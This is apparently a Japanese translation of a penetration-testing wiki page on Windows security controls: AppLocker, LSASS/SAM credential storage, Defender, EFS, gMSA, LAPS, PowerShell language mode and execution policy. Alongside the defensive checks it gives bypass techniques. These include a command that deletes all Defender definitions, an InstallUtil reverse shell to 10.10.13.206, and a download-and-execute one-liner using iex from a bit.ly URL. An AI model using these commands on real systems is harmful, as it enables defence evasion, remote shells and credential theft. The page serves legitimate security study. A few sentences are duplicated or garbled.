# <span class="translation-source-anchor" id="windows-security-controls"></span>Windowsのセキュリティ制御

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker ポリシー

アプリケーションのホワイトリストとは、システム上に存在し、実行することを許可された承認済みソフトウェアアプリケーションまたは実行可能ファイルの一覧です。その目的は、組織固有のビジネスニーズに沿わない有害なマルウェアや未承認ソフトウェアから環境を保護することです。

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) は、Microsoft の **アプリケーションのホワイトリスト化ソリューション**であり、システム 管理者が、ユーザーに実行を許可する**アプリケーションとファイルを制御**できます。実行可能ファイル、スクリプト、Windows インストーラーファイル、DLL、パッケージ化されたアプリ、パッケージ化されたアプリのインストーラーを**きめ細かく制御**できます。\
組織では、**cmd.exe と PowerShell.exe をブロック**し、特定のディレクトリへの書き込みアクセスを制限することがよくありますが、**これらはすべて回避できます**。

### <span class="translation-source-anchor" id="check"></span>確認

ブラックリスト／ホワイトリストに登録されているファイル／拡張子を確認します：

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` は、特定の ID に対して候補ファイルを AppLocker ポリシーに照らして評価します。トークンを使ってペイロードを実行するアカウントをテストしてください。ルールはユーザーまたはグループを対象にできるためです。`Get-AppLockerFileInformation`も、ルールの照合対象となるパス、ハッシュ、発行元のメタデータを調べるのに役立ちます。<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

拒否されたテスト結果を実際に適用されたブロックと判断する前に、**そのルールコレクションに実際に適用されている強制モード**と Application Identity サービスを確認してください。`AuditOnly`ではルールが評価されますが、実行は引き続き許可されます。一方、ルールを含むコレクションでは、`NotConfigured`は無効と同じではありません。<sup>[[7]](#references)</sup> `AppIDSvc`が停止していると、AppLocker による適用は行われません。<sup>[[9]](#references)</sup>これらの確認により、実際の回避と、そもそもファイルをブロックしていないポリシーとを区別できます。実際の回避と、そもそもファイルをブロックしていないポリシーとを区別できます。

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

制御された実行テストでは、AppLocker のイベントログを比較してください。**8003/8006**は、監査モードで EXE/DLL またはスクリプト/MSI がブロックされたはずであることを示し、**8004/8007**は実際にブロックされたことを示します。実行経路で想定されるものと同じファイル形式および ID でテストしてください。<sup>[[8]](#references)</sup>

このレジストリパスには、AppLocker によって適用される構成とポリシーが格納されており、システム上で現在適用されているルール一式を確認できます：

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>バイパス

- AppLocker ポリシーを回避するのに役立つ**書き込み可能なフォルダー**：AppLocker が`C:\Windows\System32`または`C:\Windows`内のあらゆるものの実行を許可している場合、**書き込み可能なフォルダー**を利用して**これを回避**できます。

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- 一般に**信頼されている** [**「LOLBAS」**](https://lolbas-project.github.io/)のバイナリも、AppLocker の回避に役立つ場合があります。
- **不適切に記述されたルールも回避される可能性があります**。
  - たとえば、**`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**、任意の場所に **`allowed`という名前のフォルダー**を作成すれば、許可されます。
  - 組織は、**`%System32%\WindowsPowerShell\v1.0\powershell.exe`実行可能ファイルのブロック**に重点を置きがちですが、**その他**の[**PowerShell 実行可能ファイルの場所**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations)、たとえば`%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe`や`PowerShell_ISE.exe`を見落としています。
- システムへの負荷が増大し、何も壊れないことを確かめるために多くのテストが必要となるため、**DLL の適用が有効になっていることはほとんどありません**。そのため、**DLL をバックドアとして使えば AppLocker の回避に役立ちます**。
- [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)または[**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)を使用すると、任意のプロセスで**Powershell**コードを実行し、AppLockerを回避できます。詳細については、こちらを確認してください：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>認証情報の保存場所

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>セキュリティ アカウント マネージャー（SAM）

ローカルの認証情報はこのファイルに保存されており、パスワードはハッシュ化されています。

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>ローカル セキュリティ機関（LSA）- LSASS

シングルサインオンのため、このサブシステムの**メモリ**に**認証情報**（ハッシュ化済み）が**保存**されています。\
**LSA**はローカルの**セキュリティ ポリシー**（パスワード ポリシー、ユーザーのアクセス許可など）、**認証**、**アクセストークン**などを管理します。\
ローカル ログインの場合、LSAは**SAM**ファイル内に提供された認証情報があるか**確認**し、ドメイン ユーザーを認証するために**ドメイン コントローラー**と**通信**します。

Kerberosチケット、NTおよびLMハッシュ、簡単に復号できるパスワードなどの**認証情報**は、**LSASSプロセス**内に**保存**されています。

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSAシークレット

LSAは一部の認証情報をディスクに保存する場合があります。

- Active Directoryのコンピューター アカウントのパスワード（ドメイン コントローラーに到達できない場合）。
- Windowsサービス アカウントのパスワード
- スケジュールされたタスクのパスワード
- その他（IISアプリケーションのパスワードなど）

### NTDS.dit

これはActive Directoryのデータベースです。ドメイン コントローラーにのみ存在します。

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender)は、Windows 10およびWindows 11、ならびに一部のWindows Serverバージョンで利用できるウイルス対策ソフトウェアです。**`WinPEAS`** などの一般的なペンテストツールを**ブロック**します。ただし、これらの**保護を回避する**方法があります。

### <span class="translation-source-anchor" id="check-1"></span>確認

**Defender**の**状態**を確認するには、PSコマンドレット **`Get-MpComputerStatus`** を実行します（有効かどうかは **`RealTimeProtectionEnabled`** の値で確認できます）。

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

列挙するには、次のコマンドも実行できます。

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>暗号化ファイルシステム（EFS）

EFSは、**対称鍵**（**ファイル暗号化キー（FEK）**）を使用してファイルを暗号化し、保護します。このキーはユーザーの**公開鍵**で暗号化され、ファイルのNTFS `$EFS`メタデータ（`$LOGGED_UTILITY_STREAM`）に保存されます。通常の`$DATA`代替データストリームでは**ありません**。<sup>[[10]](#references)</sup>復号が必要な場合は、ユーザーのデジタル証明書に対応する**秘密鍵**でFEKを復号します。構成済みのデータ回復エージェント（DRA）は、データ回復フィールドにFEKの暗号化された別のコピーを保持します。<sup>[[13]](#references)</sup>

ユーザーの操作なしで行われる**復号のシナリオ**には、次のものがあります。

- ファイルやフォルダーを[FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table)などのEFS非対応ファイルシステムに移動すると、自動的に復号されます。
- SMB/CIFSプロトコルを介してネットワーク経由で送信される暗号化ファイルは、送信前に復号されます。

この暗号化方式では、所有者は暗号化ファイルに**透過的にアクセス**できます。ただし、所有者のパスワードを変更してログインするだけでは復号できません。

**重要なポイント**：

- EFSは、ユーザーの公開鍵で暗号化された対称鍵FEKを使用します。
- 復号では、ユーザーの秘密鍵を使ってFEKにアクセスします。
- FAT32へのコピーやネットワーク経由の送信など、特定の条件下では自動的に復号されます。
- 暗号化ファイルには、所有者が追加の操作なしでアクセスできます。

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS情報を確認する

`%APPDATA%\Microsoft\Protect`の存在からEFSの使用を推測しないでください。この場所には、さまざまなWindows機能で使われるDPAPIマスターキーが保存されています。<sup>[[19]](#references)</sup>代わりに、暗号化ファイルに対して`cipher /c "C:\path\file"`を実行し、ユーザー証明書と回復証明書を確認してください。`cipher /e`と`cipher /d`は、対応する秘密鍵を持つプリンシパルのファイルを暗号化および復号します。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFSファイルの復号

`cipher /c`で回復証明書が表示され、その証明書に**対応するDRA秘密鍵**をPFX形式で持っている場合は、そのPFXを現在のユーザーの証明書ストアにインポートし、その後、ファイルを復号します。<sup>[[11]](#references)[[12]](#references)</sup>新しく生成したDRA証明書では古いファイルを復号できません。ファイルの暗号化時に、その公開鍵がすでに含まれている必要があります。NTFS ACLによるアクセス権やアカウントパスワードのリセットだけでは、必要な秘密鍵は得られません。<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Authority Systemになる

この方法を使うには、**被害者ユーザー**がホスト上で**プロセス**を**実行している**必要があります。その場合、`meterpreter`セッションからユーザーのプロセストークンを偽装できます（`incognito`の`impersonate_token`）。または、ユーザーのプロセスに`migrate`できます。

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>ユーザーのパスワードを知っている場合

Mimikatzはユーザーの証明書と秘密鍵をインポートし、それらを使ってEFSで保護されたファイルを復号できます。<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>グループ管理サービスアカウント（gMSA）

Microsoftは、ITインフラストラクチャにおけるサービスアカウントの管理を簡素化するため、**グループ管理サービスアカウント（gMSA）** を開発しました。「**パスワードを無期限にする**」設定が有効になっていることの多い従来のサービスアカウントとは異なり、gMSAはより安全で管理しやすいソリューションを提供します。

- **パスワードの自動管理**：gMSAは複雑な240バイトのパスワードを使用し、通常は30日ごとにローテーションします。ドメインコントローラーはKDSキーの素材を使ってパスワードを導出するため、手動での更新は不要です。<sup>[[16]](#references)[[20]](#references)</sup>
- **セキュリティの強化**：これらのアカウントはロックアウトされず、対話型ログインにも使用できないため、セキュリティが強化されます。
- **複数ホストのサポート**：gMSAは複数のホスト間で共有できるため、複数のサーバーで実行されるサービスに最適です。
- **スケジュールされたタスクの実行**：管理サービスアカウントとは異なり、gMSAはスケジュールされたタスクの実行をサポートします。
- **SPN管理の簡素化**：コンピューターのsAMaccount情報またはDNS名が変更されると、システムがサービスプリンシパル名（SPN）を自動的に更新するため、SPN管理が簡素化されます。

ドメインコントローラーは、KDSから導出したパスワード素材を使って、読み取り時にLDAP属性 _**msDS-ManagedPassword**_ を構築します。この値は、独立して保存されたパスワードではありません。通常は30日ごとに変更されます。<sup>[[20]](#references)</sup>返される[MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)は**暗号化されたパスワードではありません**：その`CurrentPassword`フィールドには平文のパスワードが含まれます。<sup>[[14]](#references)</sup>アクセス権は`msDS-GroupMSAMembership`に基づいて確認されるため、取得権限を与えられたすべてのプリンシパルが対象になります。管理者やサービスホストだけが対象ではありません。<sup>[[15]](#references)</sup>LDAP接続では、LDAPSやSASLシーリングなどによって機密性を確保する必要があります。<sup>[[20]](#references)</sup>

KDSルートキーの漏えい後にオフラインでパスワードを導出する方法については、[Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md)を参照してください。

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

このパスワードは[**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)で読み取れます：

```
/GMSAPasswordReader --AccountName jkohler
```

[**詳しくはこの記事をご覧ください**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

また、[このウェブページ](https://cube0x0.github.io/Relaying-for-gMSA/)で、**NTLMリレー攻撃**を実行して**読み取る** **パスワード**を**読み取る**方法も確認してください。<sup>[[3]](#references)</sup>

## LAPS

列挙時には、**従来のMicrosoft LAPS**とネイティブの**Windows LAPS**実装を区別してください。Windows LAPSは2023年4月11日のWindows更新プログラムで提供され、管理対象のローカル管理者パスワードを**Windows Server Active Directory**または**Microsoft Entra ID**にバックアップできます。ADを利用する展開環境では、パスワードの暗号化、暗号化されたパスワード履歴の保持、ドメインコントローラーのDSRMパスワードの管理も可能です。ダウンロード可能な従来版MSIは新しいWindowsバージョンでは非推奨ですが、Windows LAPSは従来版エミュレーションモードで動作できます。<sup>[[6]](#references)</sup>

従来の Microsoft LAPS と Windows LAPS は別々の実装であるため、属性やコマンドレットに固有の攻撃を行う前に、どちらが導入されているかを特定してください。リンク先のページでは、ここで手順を重複して説明することなく、検出、ACL の列挙、取得、有効期限の操作、オフラインでの復旧について解説しています。<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PowerShell の制約付き言語モード

PowerShell の[**制約付き言語モード**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/)は、COM オブジェクトのブロック、承認済みの .NET 型のみの許可、XAML ベースのワークフローや PowerShell クラスなど、PowerShell を効果的に使用するために必要な多くの機能を**制限します**。

### <span class="translation-source-anchor" id="check-2"></span>**確認**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>バイパス

`powershell.exe -Version 2`は、PowerShell 2 エンジンがオプションとしてインストールされているホストでのみ利用できた、旧式のダウングレード手段です。更新済みの Windows 11 24H2 または Windows Server 2025 には含まれなくなっているため、現在の CLM 回避手段として扱わないでください。<sup>[[17]](#references)</sup> アプリケーション制御下では、PowerShell は信頼されていないコードを制約付き言語モードで実行し、ポリシーで信頼されたスクリプトはフル言語モードで実行できます。<sup>[[18]](#references)</sup>

古い構成では、[**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM)を使用できます。\
**コンパイルするには、** **場合によっては** _**参照の追加**_ -> _参照_ ->_参照_ を選び、次を追加する必要があります。`C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll`さらに、**プロジェクトを .Net4.5 に変更してください**。

#### <span class="translation-source-anchor" id="direct-bypass"></span>直接的な回避方法：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>リバースシェル：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

[**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)または[**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)を使用すると、任意のプロセス内で**PowerShell**コードを実行し、制約付きモードを回避できます。詳細については、こちらを確認してください：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PowerShell の実行ポリシー

既定では**Restricted（制限）** に設定されています。このポリシーを回避する主な方法：<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

詳しくは[こちら](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>セキュリティ サポート プロバイダー インターフェイス（SSPI）

ユーザーの認証に使用できる API です。

SSPI は、通信しようとする 2 台のマシンに適したプロトコルを見つける役割を担います。この場合、推奨される方式は Kerberos です。次に SSPI が使用する認証プロトコルをネゴシエートします。これらの認証プロトコルはセキュリティ サポート プロバイダー（SSP）と呼ばれ、各 Windows マシン内に DLL として配置されており、通信するには両方のマシンが同じプロトコルをサポートしている必要があります。

### <span class="translation-source-anchor" id="main-ssps"></span>主なSSP

- **Kerberos**：推奨方式
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1**と**NTLMv2**：互換性上の理由
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**：WebサーバーとLDAPで使用。パスワードはMD5ハッシュ形式
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**：SSLとTLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**：使用するプロトコル（KerberosまたはNTLM）をネゴシエートします。デフォルトはKerberosです。
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>ネゴシエーションでは、複数の方式が提示される場合も、1つだけ提示される場合もあります。

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - ユーザーアカウント制御

[ユーザーアカウント制御（UAC）](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works)は、**昇格された操作に対する同意を求めるプロンプト**を表示する機能です。

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [AppLockerとPowerShellの制約付き言語モードを回避する](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [手順：EFSファイルを復号する](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [gMSAのリレー](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [PowerShell実行ポリシーを回避する15の方法](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [AppLockerのWindows PowerShellコマンドレットを使用する](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Windows LAPSの概要](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [AppLockerルールの操作](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [AppLockerでイベント ビューアーを使用する](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLockerのプロセスと相互作用](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [ファイルストリーム（ローカル ファイル システム）](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Cipherコマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Certutilコマンド](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [回復エージェントのEFS秘密鍵をバックアップする](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [ms-DS-GroupMSAMembership属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [セキュリティで保護されたグループ管理サービス アカウント](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Windows クライアントから削除された機能](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [App Control を使用して PowerShell をセキュリティで保護する](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [イベント 4693 と DPAPI マスター キー](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [msDS-ManagedPassword の構成](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
